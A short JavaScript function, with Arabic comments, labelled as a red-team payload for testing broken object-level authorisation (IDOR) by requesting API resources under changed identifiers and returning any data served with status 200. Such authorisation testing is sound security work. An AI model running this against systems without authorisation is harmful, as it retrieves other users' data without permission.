/**
 * Red Team Payload: BOLA/IDOR Detection
 * الهدف: اختبار الوصول غير المصرح به للموارد عبر تغيير المعرفات في الـ Endpoints
 */
async function testBOLA(targetUrl, resourceId, authToken) {
    try {
        const response = await fetch(`${targetUrl}/api/v1/resource/${resourceId}`, {
            method: 'GET',
            headers: {
                'Authorization': `Bearer ${authToken}`,
                'Content-Type': 'application/json'
            }
        });
        if (response.status === 200) {
            console.log(`[!] ثغرة محتملة في المورد: ${resourceId}`);
            return await response.json();
        }
    } catch (error) {
        console.error('Error during payload execution:', error);
    }
}